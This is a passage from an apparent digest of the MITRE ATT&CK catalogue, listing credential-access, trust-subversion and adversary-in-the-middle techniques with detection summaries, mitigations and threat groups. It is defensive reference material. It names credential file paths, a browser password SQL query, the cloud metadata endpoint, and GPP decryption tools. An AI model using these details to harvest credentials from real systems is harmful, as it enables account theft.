Detection: Detect Credential Discovery via Windows Registry Enumeration - Defenders observe command-line executions or API-based registry reads targeting sensitive paths like HKLM or HKCU with keyword filters such as 'password', 'cred', or 'logon'. Typically performed by Reg.exe, PowerShell, custom binaries, or o
Mitigations: Password Policies; Privileged Account Management; Audit
Used by: APT32, RedCurl, VOID MANTICORE

### T1552.003 Shell History
Tactics: credential-access. Platforms: Linux, macOS, Windows.
Adversaries may search the command history on compromised systems for insecurely stored credentials. On Linux and macOS systems, shells such as Bash and Zsh keep track of the commands users type on the command-line with the "history" utility. Once a user logs out, the history is flushed to the user's history file. For each user, this file resides at the same location: for example, `~/.bash_history` or `~/.zsh_history`. Typically, these files keep track of the user's last 1000 commands. On Windows, PowerShell has both a command history that is wiped after the session ends, and one that contains commands used in all sessions and is persistent. The default location for persistent history can be
Detection: Detect Access and Parsing of .bash_history Files for Credential Harvesting - A process outside of interactive shell context reads ~/.bash_history directly (e.g., using cat, less, grep), often shortly after privilege escalation or user switch (su/sudo). This may be followed by credential scanning in memory or file wr
Mitigations: Operating System Configuration
Used by: APT38

### T1552.004 Private Keys
Tactics: credential-access. Platforms: Linux, macOS, Network Devices, Windows.
Adversaries may search for private key certificate files on compromised systems for insecurely stored credentials. Private cryptographic keys and certificates are used for authentication, encryption/decryption, and digital signatures. Common key and certificate file extensions include: .key, .pgp, .gpg, .ppk, .p12, .pem, .pfx, .cer, .p7b, .asc. Adversaries may also look in common key directories, such as `~/.ssh` for SSH keys on * nix-based systems or `C:&#92;Users&#92;(username)&#92;.ssh&#92;` on Windows. Adversary tools may also search compromised systems for file extensions relating to cryptographic keys and certificates. When a device is registered to Entra ID, a device key and a transpo
Detection: Detect Suspicious Access to Private Key Files and Export Attempts Across Platforms - A process (non-system or user-initiated) accesses private key files in user profile paths or system certificate stores followed by potential network connections or compression activity.
Mitigations: Password Policies; Restrict File and Directory Permissions; Audit; Encrypt Sensitive Information
Used by: APT38, Kimsuky, Rocke, Scattered Spider, Storm-0501, TeamPCP

### T1552.005 Cloud Instance Metadata API
Tactics: credential-access. Platforms: IaaS.
Adversaries may attempt to access the Cloud Instance Metadata API to collect credentials and other sensitive data. Most cloud service providers support a Cloud Instance Metadata API which is a service provided to running virtual instances that allows applications to access information about the running virtual instance. Available information generally includes name, security group, and additional metadata including sensitive data such as credentials and UserData scripts that may contain additional secrets. The Instance Metadata API is provided as a convenience to assist in managing applications and is accessible by anyone who can access the instance. A cloud metadata API has been used in at 
Detection: Detect Access to Cloud Instance Metadata API (IaaS) - Detects access attempts to cloud instance metadata endpoints (e.g., 169.254.169.254) from virtual machines or containerized workloads. This includes both direct access and SSRF exploitation patterns.
Mitigations: Limit Access to Resource Over Network; Disable or Remove Feature or Program; Filter Network Traffic
Used by: TeamTNT

### T1552.006 Group Policy Preferences
Tactics: credential-access. Platforms: Windows.
Adversaries may attempt to find unsecured credentials in Group Policy Preferences (GPP). GPP are tools that allow administrators to create domain policies with embedded credentials. These policies allow administrators to set local accounts. These group policies are stored in SYSVOL on a domain controller. This means that any domain user can view the SYSVOL share and decrypt the password (using the AES key that has been made public). The following tools and scripts can be used to gather and decrypt the password file from Group Policy Preference XML files: * Metasploit’s post exploitation module: `post/windows/gather/credentials/gpp` * Get-GPPPassword * gpprefdecrypt.py On the SYSVOL share, ad
Detection: Detect Access and Decryption of Group Policy Preference (GPP) Credentials in SYSVOL - Correlates file enumeration of XML files in the SYSVOL share with suspicious process execution that decodes or reads encrypted credentials embedded in Group Policy Preference files (e.g., Get-GPPPassword.ps1, gpprefdecrypt.py, Metasploit). 
Mitigations: Audit; Update Software; Active Directory Configuration
Used by: APT33, Wizard Spider

### T1552.007 Container API
Tactics: credential-access. Platforms: Containers.
Adversaries may gather credentials via APIs within a containers environment. APIs in these environments, such as the Docker API and Kubernetes APIs, allow a user to remotely manage their container resources and cluster components. An adversary may access the Docker API to collect logs that contain credentials to cloud, container, and various other resources in the environment. An adversary with sufficient permissions, such as via a pod's service account, may also use the Kubernetes API to retrieve credentials from the Kubernetes API server. These credentials may include those needed for Docker API authentication or secrets from Kubernetes cluster components.
Detection: Detect Abuse of Container APIs for Credential Access - Detection correlates anomalous Docker or Kubernetes API requests with access to logs, secrets, or service accounts. Observes unauthorized use of `docker logs`, `kubectl get secrets`, or direct API calls to Kubernetes API server endpoints. I
Mitigations: Privileged Account Management; Limit Access to Resource Over Network; Network Segmentation; User Account Management

### T1552.008 Chat Messages
Tactics: credential-access. Platforms: SaaS, Office Suite.
Adversaries may directly collect unsecured credentials stored or passed through user communication services. Credentials may be sent and stored in user chat communication applications such as email, chat services like Slack or Teams, collaboration tools like Jira or Trello, and any other services that support user communication. Users may share various forms of credentials (such as usernames and passwords, API keys, or authentication tokens) on private or public corporate internal communications channels. Rather than accessing the stored chat logs (i.e., Credentials In Files), adversaries may directly access credentials within these services on the user endpoint, through servers hosting the 
Detection: Detect Unsecured Credentials Shared in Chat Messages - Detection correlates message events in email and collaboration tools (e.g., Outlook, Teams) that contain regex-like patterns resembling credentials, API keys, or tokens. Anomalous forwarding or bulk copy activity of chat/email content conta
Mitigations: Audit; User Training
Used by: LAPSUS$

### T1553 Subvert Trust Controls
Tactics: defense-impairment. Platforms: Linux, macOS, Windows.
Adversaries may undermine security controls that will either warn users of untrusted activity or prevent execution of untrusted programs. Operating systems and security products may contain mechanisms to identify programs or websites as possessing some level of trust. Examples of such features would include a program being allowed to run because it is signed by a valid code signing certificate, a program prompting the user with a warning because it has an attribute set from being downloaded from the Internet, or getting an indication that you are about to connect to an untrusted site. Adversaries may attempt to subvert these trust mechanisms. The method adversaries use will depend on the spe
Detection: Detect Subversion of Trust Controls via Certificate, Registry, and Attribute Manipulation - Detection correlates abnormal installation or modification of root or code-signing certificates, creation/modification of suspicious registry keys for trust providers, and unusual module loads from non-standard locations. Identifies unsigne
Mitigations: Execution Prevention; Operating System Configuration; Privileged Account Management; Restrict Registry Permissions; Software Configuration
Used by: Axiom

### T1553.001 Gatekeeper Bypass
Tactics: defense-impairment. Platforms: macOS.
Adversaries may modify file attributes and subvert Gatekeeper functionality to evade user prompts and execute untrusted programs. Gatekeeper is a set of technologies that act as layer of Apple’s security model to ensure only trusted applications are executed on a host. Gatekeeper was built on top of File Quarantine in Snow Leopard (10.6, 2009) and has grown to include Code Signing, security policy compliance, Notarization, and more. Gatekeeper also treats applications running for the first time differently than reopened applications. Based on an opt-in system, when files are downloaded an extended attribute (xattr) called `com.apple.quarantine` (also known as a quarantine flag) can be set on
Detection: Detect Gatekeeper Bypass via Quarantine Flag and Trust Control Manipulation - Correlates suspicious removal or modification of the com.apple.quarantine extended attribute, manipulation of LSFileQuarantineEnabled values in Info.plist, and unexpected process execution of unsigned or non-notarized binaries. Also monitor
Mitigations: Execution Prevention

### T1553.002 Code Signing
Tactics: defense-impairment. Platforms: macOS, Windows.
Adversaries may create, acquire, or steal code signing materials to sign their malware or tools. Code signing provides a level of authenticity on a binary from the developer and a guarantee that the binary has not been tampered with. The certificates used during an operation may be created, acquired, or stolen by the adversary. Unlike Invalid Code Signature, this activity will result in a valid signature. Code signing to verify software on first run can be used on modern Windows and macOS systems. It is not used on Linux due to the decentralized nature of the platform. Code signing certificates may be used to bypass security policies that require signed code to execute on a system.
Detection: Detect Suspicious or Malicious Code Signing Abuse - Detects execution of binaries signed with unusual or recently issued certificates, correlation of process execution with abnormal publisher metadata, and mismatched certificate chains. Monitors for revoked or unknown code signing certificat
Used by: APT41, CopyKittens, Daggerfly, Darkhotel, FIN6, FIN7

### T1553.003 SIP and Trust Provider Hijacking
Tactics: defense-impairment. Platforms: Windows.
Adversaries may tamper with SIP and trust provider components to mislead the operating system and application control tools when conducting signature validation checks. In user mode, Windows Authenticode digital signatures are used to verify a file's origin and integrity, variables that may be used to establish trust in signed code (ex: a driver with a valid Microsoft signature may be handled as safe). The signature validation process is handled via the WinVerifyTrust application programming interface (API) function, which accepts an inquiry and coordinates with the appropriate trust provider, which is responsible for validating parameters of a signature. Because of the varying executable fi
Detection: Detection Strategy for Subvert Trust Controls using SIP and Trust Provider Hijacking. - Detection of anomalous registry modifications to Subject Interface Packages (SIPs) or trust provider DLL mappings, unexpected loading of non-Microsoft cryptographic modules, or attempts to redirect WinVerifyTrust validation logic. Defender 
Mitigations: Execution Prevention; Restrict Registry Permissions; Restrict File and Directory Permissions

### T1553.004 Install Root Certificate
Tactics: defense-impairment. Platforms: Linux, macOS, Windows.
Adversaries may install a root certificate on a compromised system to avoid warnings when connecting to adversary controlled web servers. Root certificates are used in public key cryptography to identify a root certificate authority (CA). When a root certificate is installed, the system or application will trust certificates in the root's chain of trust that have been signed by the root certificate. Certificates are commonly used for establishing secure TLS/SSL communications within a web browser. When a user attempts to browse a website that presents a certificate that is not trusted an error message will be displayed to warn the user of the security risk. Depending on the security settings
Detection: Detection Strategy for Subvert Trust Controls via Install Root Certificate. - Detection of unauthorized modifications to Windows root certificate stores by monitoring registry keys, certificate installation processes, and creation of new certificate entries not in baseline trusted lists.
Mitigations: Software Configuration; Operating System Configuration

### T1553.005 Mark-of-the-Web Bypass
Tactics: defense-impairment. Platforms: Windows.
Adversaries may abuse specific file formats to subvert Mark-of-the-Web (MOTW) controls. In Windows, when files are downloaded from the Internet, they are tagged with a hidden NTFS Alternate Data Stream (ADS) named `Zone.Identifier` with a specific value known as the MOTW. Files that are tagged with MOTW are protected and cannot perform certain actions. For example, starting in MS Office 10, if a MS Office file has the MOTW, it will open in Protected View. Executables tagged with the MOTW will be processed by Windows Defender SmartScreen that compares files with an allowlist of well-known executables. If the file is not known/trusted, SmartScreen will prevent the execution and warn the user n
Detection: Detect Mark-of-the-Web (MOTW) Bypass via Container and Disk Image Files - Detects extraction or mounting of container/archive files (e.g., .iso, .vhd, .zip) that originated from the Internet but whose contained files lack Zone.Identifier MOTW tagging. Correlates file creation metadata with subsequent execution of
Mitigations: Disable or Remove Feature or Program; Execution Prevention
Used by: APT29, APT38, TA505

### T1553.006 Code Signing Policy Modification
Tactics: defense-impairment. Platforms: macOS, Windows.
Adversaries may modify code signing policies to enable execution of unsigned or self-signed code. Code signing provides a level of authenticity on a program from a developer and a guarantee that the program has not been tampered with. Security controls can include enforcement mechanisms to ensure that only valid, signed code can be run on an operating system. Some of these security controls may be enabled by default, such as Driver Signature Enforcement (DSE) on Windows or System Integrity Protection (SIP) on macOS. Other such controls may be disabled by default but are configurable through application controls, such as only allowing signed Dynamic-Link Libraries (DLLs) to execute on a syste
Detection: Detect Code Signing Policy Modification (Windows & macOS) - Monitors execution of administrative utilities (e.g., bcdedit.exe) or registry modifications that disable Driver Signature Enforcement (DSE) or enable Test Signing. Correlates command-line activity, registry changes, and subsequent process 
Mitigations: Privileged Account Management; Boot Integrity; Restrict Registry Permissions
Used by: APT39, Turla

### T1554 Compromise Host Software Binary
Tactics: persistence. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may modify host software binaries to establish persistent access to systems. Software binaries/executables provide a wide range of system commands or services, programs, and libraries. Common software binaries are SSH clients, FTP clients, email clients, web browsers, and many other user or server applications. Adversaries may establish persistence through modifications to host software binaries. For example, an adversary may replace or otherwise infect a legitimate application binary (or support files) with a backdoor. Since these binaries may be routinely executed by applications or the user, the adversary can leverage this for persistent access to the host. An adversary may al
Detection: Detect Compromise of Host Software Binaries - Monitors for unexpected modifications of system or application binaries, particularly signed executables. Correlates file write events with subsequent unsigned or anomalously signed process execution, and checks for tampered binaries outsid
Mitigations: Code Signing
Used by: APT5, UNC3886

### T1555 Credentials from Password Stores
Tactics: credential-access. Platforms: IaaS, Linux, macOS, Windows.
Adversaries may search for common password storage locations to obtain user credentials. Passwords are stored in several places on a system, depending on the operating system or application holding the credentials. There are also specific applications and services that store passwords to make them easier for users to manage and maintain, such as password managers and cloud secrets vaults. Once credentials are obtained, they can be used to perform lateral movement and access restricted information.
Detection: Detect Credentials Access from Password Stores - Monitors suspicious access to password stores such as LSASS, DPAPI, Windows Credential Manager, or browser credential databases. Detects anomalous process-to-process access (e.g., Mimikatz accessing LSASS) and correlation of credential stor
Mitigations: Privileged Account Management; Update Software; Password Policies
Used by: APT33, APT38, APT39, APT41, Evilnum, FIN6

### T1555.001 Keychain
Tactics: credential-access. Platforms: macOS.
Adversaries may acquire credentials from Keychain. Keychain (or Keychain Services) is the macOS credential management system that stores account names, passwords, private keys, certificates, sensitive application data, payment data, and secure notes. There are three types of Keychains: Login Keychain, System Keychain, and Local Items (iCloud) Keychain. The default Keychain is the Login Keychain, which stores user passwords and information. The System Keychain stores items accessed by the operating system, such as items shared among users on a host. The Local Items (iCloud) Keychain is used for items synced with Apple’s iCloud service. Keychains can be viewed and edited through the Keychain A
Detection: Detect Access to macOS Keychain for Credential Theft - Detects suspicious access to macOS Keychain files and APIs. Observes processes invoking the 'security' utility or accessing Keychain databases directly, correlates these with abnormal parent process lineage or unexpected user context. Monit
Mitigations: Password Policies
Used by: APT38, Contagious Interview

### T1555.002 Securityd Memory
Tactics: credential-access. Platforms: Linux, macOS.
An adversary with root access may gather credentials by reading `securityd`’s memory. `securityd` is a service/daemon responsible for implementing security protocols such as encryption and authorization. A privileged adversary may be able to scan through `securityd`'s memory to find the correct sequence of keys to decrypt the user’s logon keychain. This may provide the adversary with various plaintext passwords, such as those for users, WiFi, mail, browsers, certificates, secure notes, etc. In OS X prior to El Capitan, users with root access can read plaintext keychain passwords of logged-in users because Apple’s keychain implementation allows these credentials to be cached so that users are
Detection: Detect Suspicious Access to securityd Memory for Credential Extraction - Detects suspicious memory access attempts targeting the `securityd` process. Observes tools invoking process memory read operations (e.g., ptrace, task_for_pid) against `securityd`. Correlates with anomalous parent process lineage, root pri

### T1555.003 Credentials from Web Browsers
Tactics: credential-access. Platforms: Linux, macOS, Windows.
Adversaries may acquire credentials from web browsers by reading files specific to the target browser. Web browsers commonly save credentials such as website usernames and passwords so that they do not need to be entered manually in the future. Web browsers typically store the credentials in an encrypted format within a credential store; however, methods exist to extract plaintext credentials from web browsers. For example, on Windows systems, encrypted credentials may be obtained from Google Chrome by reading a database file, `AppData\Local\Google\Chrome\User Data\Default\Login Data` and executing a SQL query: `SELECT action_url, username_value, password_value FROM logins;`. The plaintext p
Detection: Detect Suspicious Access to Browser Credential Stores - Detects unauthorized access to web browser credential stores (e.g., Chrome Login Data, Edge Credential Locker) by processes other than the browser itself. Correlates file reads of credential databases with subsequent API calls to `CryptUnpr
Mitigations: Update Software; User Account Management; User Training; Restrict Web-Based Content; Password Policies
Used by: APT3, APT33, APT37, APT38, APT41, APT42

### T1555.004 Windows Credential Manager
Tactics: credential-access. Platforms: Windows.
Adversaries may acquire credentials from the Windows Credential Manager. The Credential Manager stores credentials for signing into websites, applications, and/or devices that request authentication through NTLM or Kerberos in Credential Lockers (previously known as Windows Vaults). The Windows Credential Manager separates website credentials from application or network credentials in two lockers. As part of Credentials from Web Browsers, Internet Explorer and Microsoft Edge website credentials are managed by the Credential Manager and are stored in the Web Credentials locker. Application and network credentials are stored in the Windows Credentials locker. Credential Lockers store credentia
Detection: Detect Suspicious Access to Windows Credential Manager - Detects unauthorized access to Windows Credential Manager through anomalous process execution (vaultcmd.exe, rundll32.exe keymgr.dll), suspicious API calls (CredEnumerateA), or direct file access to Credential Locker files. Correlates proce
Mitigations: Disable or Remove Feature or Program
Used by: OilRig, Stealth Falcon, Turla, Wizard Spider

### T1555.005 Password Managers
Tactics: credential-access. Platforms: Linux, macOS, Windows.
Adversaries may acquire user credentials from third-party password managers. Password managers are applications designed to store user credentials, normally in an encrypted database. Credentials are typically accessible after a user provides a master password that unlocks the database. After the database is unlocked, these credentials may be copied to memory. These databases can be stored as files on disk. Adversaries may acquire user credentials from password managers by extracting the master password and/or plain-text credentials from memory. Adversaries may extract credentials from memory via Exploitation for Credential Access. Adversaries may also try brute forcing via Password Guessing 
Detection: Detect Unauthorized Access to Password Managers - Detection of suspicious access to password manager processes (KeePass, 1Password, LastPass, Bitwarden) through abnormal process injection, memory reads, or command-line usage of vault-related DLLs. Correlates process creation with OS API ca
Mitigations: Update Software; User Account Management; User Training; Software Configuration; Password Policies
Used by: Fox Kitten, Indrik Spider, LAPSUS$, Scattered Spider, Storm-0501, Threat Group-3390

### T1555.006 Cloud Secrets Management Stores
Tactics: credential-access. Platforms: IaaS.
Adversaries may acquire credentials from cloud-native secret management solutions such as AWS Secrets Manager, GCP Secret Manager, Azure Key Vault, and Terraform Vault. Secrets managers support the secure centralized management of passwords, API keys, and other credential material. Where secrets managers are in use, cloud services can dynamically acquire credentials via API requests rather than accessing secrets insecurely stored in plain text files or environment variables. If an adversary is able to gain sufficient privileges in a cloud environment – for example, by obtaining the credentials of high-privileged Cloud Accounts or compromising a service that has permission to retrieve secrets
Detection: Detect Unauthorized Access to Cloud Secrets Management Stores - Detection of suspicious access to cloud-native secret management systems (AWS Secrets Manager, GCP Secret Manager, Azure Key Vault, HashiCorp Vault). Focuses on abnormal secret retrieval activity, such as secrets being accessed by unusual i
Mitigations: Privileged Account Management
Used by: HAFNIUM, Storm-0501, TeamPCP

### T1556 Modify Authentication Process
Tactics: defense-impairment, persistence, credential-access. Platforms: IaaS, Identity Provider, Linux, macOS, Network Devices, Office Suite, SaaS, Windows.
Adversaries may modify authentication mechanisms and processes to access user credentials or enable otherwise unwarranted access to accounts. The authentication process is handled by mechanisms, such as the Local Security Authentication Server (LSASS) process and the Security Accounts Manager (SAM) on Windows, pluggable authentication modules (PAM) on Unix-based systems, and authorization plugins on MacOS systems, responsible for gathering, storing, and validating credentials. By modifying an authentication process, an adversary may be able to authenticate to a service or system without using Valid Accounts. Adversaries may maliciously modify a part of this process to either reveal credentia
Detection: Detect Modification of Authentication Processes Across Platforms - Detects modification of LSASS and authentication DLLs, suspicious registry changes to password filter packages, and abnormal process access to lsass.exe. Correlates registry modifications, DLL loads, and process handle access events.
Mitigations: Restrict Registry Permissions; Multi-factor Authentication; Password Policies; Restrict File and Directory Permissions; User Account Management
Used by: FIN13, Salt Typhoon

### T1556.001 Domain Controller Authentication
Tactics: defense-impairment, persistence, credential-access. Platforms: Windows.
Adversaries may patch the authentication process on a domain controller to bypass the typical authentication mechanisms and enable access to accounts. Malware may be used to inject false credentials into the authentication process on a domain controller with the intent of creating a backdoor used to access any user’s account and/or credentials (ex: Skeleton Key). Skeleton key works through a patch on an enterprise domain controller authentication process (LSASS) with credentials that adversaries may use to bypass the standard authentication system. Once patched, an adversary can use the injected password to successfully authenticate as any domain user account (until the skeleton key is erase
Detection: Detect Domain Controller Authentication Process Modification (Skeleton Key) - Detects anomalous process access to LSASS on domain controllers, suspicious module loads of authentication DLLs, and registry or file modifications indicative of Skeleton Key–style patching. Correlates LSASS access attempts with subsequent 
Mitigations: Privileged Account Management; Privileged Process Integrity; Multi-factor Authentication; User Training
Used by: Chimera

### T1556.002 Password Filter DLL
Tactics: defense-impairment, persistence, credential-access. Platforms: Windows.
Adversaries may register malicious password filter dynamic link libraries (DLLs) into the authentication process to acquire user credentials as they are validated. Windows password filters are password policy enforcement mechanisms for both domain and local accounts. Filters are implemented as DLLs containing a method to validate potential passwords against password policies. Filter DLLs can be positioned on local computers for local accounts and/or domain controllers for domain accounts. Before registering new passwords in the Security Accounts Manager (SAM), the Local Security Authority (LSA) requests validation from each registered filter. Any potential changes cannot take effect until ev
Detection: Detect Malicious Password Filter DLL Registration - Detects suspicious registration of new password filter DLLs into the authentication process. Correlates registry modifications to LSASS Notification Packages with subsequent DLL creation and loading events. Observes anomalous file placement
Mitigations: Operating System Configuration
Used by: MirrorFace, OilRig, Strider

### T1556.003 Pluggable Authentication Modules
Tactics: defense-impairment, persistence, credential-access. Platforms: Linux, macOS.
Adversaries may modify pluggable authentication modules (PAM) to access user credentials or enable otherwise unwarranted access to accounts. PAM is a modular system of configuration files, libraries, and executable files which guide authentication for many services. The most common authentication module is `pam_unix.so`, which retrieves, sets, and verifies account authentication information in `/etc/passwd` and `/etc/shadow`. Adversaries may modify components of the PAM system to create backdoors. PAM components, such as `pam_unix.so`, can be patched to accept arbitrary adversary supplied values as legitimate credentials. Malicious modifications to the PAM system may also be abused to steal 
Detection: Detect Malicious Modification of Pluggable Authentication Modules (PAM) - Detects unauthorized modifications to PAM configuration files or shared object modules. Correlates file modification events under /etc/pam.d/ or /lib/security/ with unusual authentication activity such as multiple simultaneous logins, off-h
Mitigations: Multi-factor Authentication; Privileged Account Management

### T1556.004 Network Device Authentication
Tactics: defense-impairment, persistence, credential-access. Platforms: Network Devices.
Adversaries may use Patch System Image to hard code a password in the operating system, thus bypassing of native authentication mechanisms for local accounts on network devices. Modify System Image may include implanted code to the operating system for network devices to provide access for adversaries using a specific password. The modification includes a specific password which is implanted in the operating system image via the patch. Upon authentication attempts, the inserted code will first check to see if the user input is the password. If so, access is granted. Otherwise, the implanted code will pass the credentials on for verification of potentially valid credentials.
Detection: Detect Modification of Network Device Authentication via Patched System Images - Detects unauthorized modification of network device authentication by correlating OS image file changes, checksum mismatches, or memory verification failures with anomalous authentication events. Focus is on behaviors where patched images i
Mitigations: Privileged Account Management; Multi-factor Authentication

### T1556.005 Reversible Encryption
Tactics: defense-impairment, persistence, credential-access. Platforms: Windows.
An adversary may abuse Active Directory authentication encryption properties to gain access to credentials on Windows systems. The `AllowReversiblePasswordEncryption` property specifies whether reversible password encryption for an account is enabled or disabled. By default this property is disabled (instead storing user credentials as the output of one-way hashing functions) and should not be enabled unless legacy or other software require it. If the property is enabled and/or a user changes their password after it is enabled, an adversary may be able to obtain the plaintext of passwords created/changed after the property was enabled. To decrypt the passwords, an adversary needs four compon
Detection: Detect Modification of Authentication Process via Reversible Encryption - Detects enabling of reversible password encryption in Active Directory or Group Policy, suspicious PowerShell commands modifying AD user properties, and unusual account configuration changes correlated with policy modifications. Multi-event
Mitigations: Privileged Account Management; Password Policies

### T1556.006 Multi-Factor Authentication
Tactics: defense-impairment, persistence, credential-access. Platforms: IaaS, Identity Provider, Linux, macOS, Office Suite, SaaS, Windows.
Adversaries may disable or modify multi-factor authentication (MFA) mechanisms to enable persistent access to compromised accounts. Once adversaries have gained access to a network by either compromising an account lacking MFA or by employing an MFA bypass method such as Multi-Factor Authentication Request Generation, adversaries may leverage their access to modify or completely disable MFA defenses. This can be accomplished by abusing legitimate features, such as excluding users from Azure AD Conditional Access Policies, registering a new yet vulnerable/adversary-controlled MFA method, or by manually patching MFA programs and configuration files to bypass expected functionality. For example
Detection: Detect MFA Modification or Disabling Across Platforms - Detects registry and Group Policy modifications that disable or weaken MFA, suspicious PowerShell usage modifying MFA-related attributes, and anomalous login sessions succeeding without expected MFA challenge.
Mitigations: User Account Management; Audit; Multi-factor Authentication
Used by: Scattered Spider

### T1556.007 Hybrid Identity
Tactics: defense-impairment, persistence, credential-access. Platforms: IaaS, Identity Provider, Office Suite, SaaS, Windows.
Adversaries may patch, modify, or otherwise backdoor cloud authentication processes that are tied to on-premises user identities in order to bypass typical authentication mechanisms, access credentials, and enable persistent access to accounts. Many organizations maintain hybrid user and device identities that are shared between on-premises and cloud-based environments. These can be maintained in a number of ways. For example, Microsoft Entra ID includes three options for synchronizing identities between Active Directory and Entra ID: * Password Hash Synchronization (PHS), in which a privileged on-premises account synchronizes user password hashes between Active Directory and Entra ID, allow
Detection: Detect Hybrid Identity Authentication Process Modification - Detects injection or tampering of DLLs in hybrid identity agents (e.g., AzureADConnectAuthenticationAgentService), registry or configuration changes tied to PTA/AD FS, and anomalous LSASS or AD FS module loads correlated with authentication
Mitigations: Multi-factor Authentication; Audit; Privileged Account Management
Used by: APT29

### T1556.008 Network Provider DLL
Tactics: defense-impairment, persistence, credential-access. Platforms: Windows.
Adversaries may register malicious network provider dynamic link libraries (DLLs) to capture cleartext user credentials during the authentication process. Network provider DLLs allow Windows to interface with specific network protocols and can also support add-on credential management functions. During the logon process, Winlogon (the interactive logon module) sends credentials to the local `mpnotify.exe` process via RPC. The `mpnotify.exe` process then shares the credentials in cleartext with registered credential managers when notifying that a logon event is happening. Adversaries can configure a malicious network provider DLL to receive credentials from `mpnotify.exe`. Once installed as a
Detection: Detect Network Provider DLL Registration and Credential Capture - Detects registration of new or modified network provider DLLs via registry changes, anomalous file creation of DLLs in system directories, and suspicious process activity (mpnotify.exe interacting with non-standard DLLs). Multi-event correl
Mitigations: Restrict Registry Permissions; Audit; Operating System Configuration

### T1556.009 Conditional Access Policies
Tactics: defense-impairment, persistence, credential-access. Platforms: IaaS, Identity Provider.
Adversaries may disable or modify conditional access policies to enable persistent access to compromised accounts. Conditional access policies are additional verifications used by identity providers and identity and access management systems to determine whether a user should be granted access to a resource. For example, in Entra ID, Okta, and JumpCloud, users can be denied access to applications based on their IP address, device enrollment status, and use of multi-factor authentication. In some cases, identity providers may also support the use of risk-based metrics to deny sign-ins based on a variety of indicators. In AWS and GCP, IAM policies can contain `condition` attributes that verify
Detection: Detect Conditional Access Policy Modification in Identity and Cloud Platforms - Detects modifications to IAM conditions or policies that alter authentication behavior, such as adding permissive trusted IPs, removing MFA requirements, or changing regional access restrictions. Behavioral detection focuses on anomalous po
Mitigations: User Account Management
Used by: Scattered Spider, Storm-0501

### T1557 Adversary-in-the-Middle
Tactics: credential-access, collection. Platforms: Linux, macOS, Network Devices, Windows.
Adversaries may attempt to position themselves between two or more networked devices using an adversary-in-the-middle (AiTM) technique to support follow-on behaviors such as Network Sniffing, Transmitted Data Manipulation, or replay attacks (Exploitation for Credential Access). By abusing features of common networking protocols that can determine the flow of network traffic (e.g. ARP, DNS, LLMNR, etc.), adversaries may force a device to communicate through an adversary controlled system so they can collect information or perform additional actions. For example, adversaries may manipulate victim DNS settings to enable other malicious activities such as preventing/redirecting users from access
Detection: Detect Adversary-in-the-Middle via Network and Configuration Anomalies - Detects suspicious DNS/ARP poisoning attempts, unauthorized modifications to registry/network configuration, or abnormal TLS downgrade activity. Correlates changes in system configuration with subsequent unusual network flows or authenticat
Mitigations: Filter Network Traffic; Encrypt Sensitive Information; Limit Access to Resource Over Network; Disable or Remove Feature or Program; User Training
Used by: Kimsuky, Mustang Panda, Sea Turtle

### T1557.001 Name Resolution Poisoning and SMB Relay
Tactics: credential-access, collection. Platforms: Windows.
By responding to LLMNR/NBT-NS/mDNS network traffic, adversaries may spoof an authoritative source for name resolution to force communication with an adversary controlled system. This activity may be used to collect or relay authentication materials. Link-Local Multicast Name Resolution (LLMNR) and NetBIOS Name Service (NBT-NS) are Microsoft Windows components that serve as alternate methods of host identification. LLMNR is based upon the Domain Name System (DNS) format and allows hosts on the same local link to perform name resolution for other hosts. NBT-NS identifies systems on a local network by their NetBIOS name. Multicast Domain Name System(mDNS) is a zero-configuration service used to
Detection: Detect LLMNR/NBT-NS Poisoning and SMB Relay on Windows - Detects anomalous network traffic on UDP 5355 (LLMNR) and UDP 137 (NBT-NS) combined with unauthorized SMB relay attempts, registry modifications re-enabling multicast name resolution, or suspicious service creation indicative of adversary-i
Mitigations: Disable or Remove Feature or Program; Network Intrusion Prevention; Network Segmentation; Filter Network Traffic
Used by: Lazarus Group, Wizard Spider

### T1557.002 ARP Cache Poisoning
Tactics: credential-access, collection. Platforms: Linux, Windows, macOS.
Adversaries may poison Address Resolution Protocol (ARP) caches to position themselves between the communication of two or more networked devices. This activity may be used to enable follow-on behaviors such as Network Sniffing or Transmitted Data Manipulation. The ARP protocol is used to resolve IPv4 addresses to link layer addresses, such as a media access control (MAC) address. Devices in a local network segment communicate with each other by using link layer addresses. If a networked device does not have the link layer address of a particular networked device, it may send out a broadcast ARP request to the local network to translate the IP address to a MAC address. The device with the as
Detection: Detect ARP Cache Poisoning Across Linux, Windows, and macOS - Detects anomalous ARP traffic or cache modifications on Windows endpoints that indicate ARP poisoning. Behavioral focus is on multiple IP addresses resolving to a single MAC, or unsolicited ARP replies from unauthorized devices.
Mitigations: Encrypt Sensitive Information; Network Intrusion Prevention; User Training; Disable or Remove Feature or Program; Limit Access to Resource Over Network
Used by: Cleaver, LuminousMoth

### T1557.003 DHCP Spoofing
Tactics: credential-access, collection. Platforms: Linux, Windows, macOS.
Adversaries may redirect network traffic to adversary-owned systems by spoofing Dynamic Host Configuration Protocol (DHCP) traffic and acting as a malicious DHCP server on the victim network. By achieving the adversary-in-the-middle (AiTM) position, adversaries may collect network communications, including passed credentials, especially those sent over insecure, unencrypted protocols. This may also enable follow-on behaviors such as Network Sniffing or Transmitted Data Manipulation. DHCP is based on a client-server model and has two functionalities: a protocol for providing network configuration settings from a DHCP server to a client and a mechanism for allocating network addresses to clien
Detection: Detect DHCP Spoofing Across Linux, Windows, and macOS - Detects rogue DHCP server activity and anomalous DHCP OFFER/ACK messages assigning unexpected DNS or gateway values. Detection correlates DHCP server role changes, DHCP exhaustion warnings, and sudden network configuration changes across en
Mitigations: Filter Network Traffic; Network Intrusion Prevention

### T1557.004 Evil Twin
Tactics: credential-access, collection. Platforms: Network Devices.
Adversaries may host seemingly genuine Wi-Fi access points to deceive users into connecting to malicious networks as a way of supporting follow-on behaviors such as Network Sniffing, Transmitted Data Manipulation, or Input Capture. By using a Service Set Identifier (SSID) of a legitimate Wi-Fi network, fraudulent Wi-Fi access points may trick devices or users into connecting to malicious Wi-Fi networks. Adversaries may provide a stronger signal strength or block access to Wi-Fi access points to coerce or entice victim devices into connecting to malicious networks. A Wi-Fi Pineapple – a network security auditing and penetration testing tool – may be deployed in Evil Twin attacks for ease of u
Detection: Detect Evil Twin Wi-Fi Access Points on Network Devices - Detects rogue Wi-Fi access points broadcasting the same SSID as legitimate APs with stronger signal strength, unexpected MAC/BSSID values, or inconsistent encryption settings. Correlates authentication attempts, captive portal redirections,
Mitigations: Network Intrusion Prevention; User Training
Used by: APT28

### T1558 Steal or Forge Kerberos Tickets
